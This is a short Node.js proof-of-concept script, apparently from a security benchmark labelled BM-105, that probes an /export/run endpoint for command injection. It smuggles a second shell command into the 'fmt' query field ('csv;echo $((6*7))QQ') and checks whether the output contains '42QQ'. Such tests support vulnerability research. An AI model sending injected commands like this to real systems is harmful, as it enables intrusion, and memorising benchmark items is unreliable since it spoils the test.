'use strict';

const poc = require('./lib/common');

// BM-105: command injection in /export/run (shell arithmetic proves the shell ran our text).
poc.run(async function () {
  const res = await poc.request('GET', '/export/run?' + poc.query({ fmt: 'csv;echo $((6*7))QQ' }));
  poc.finish(res.body.includes('42QQ'), 'output ' + JSON.stringify(res.body.slice(0, 80)));
});
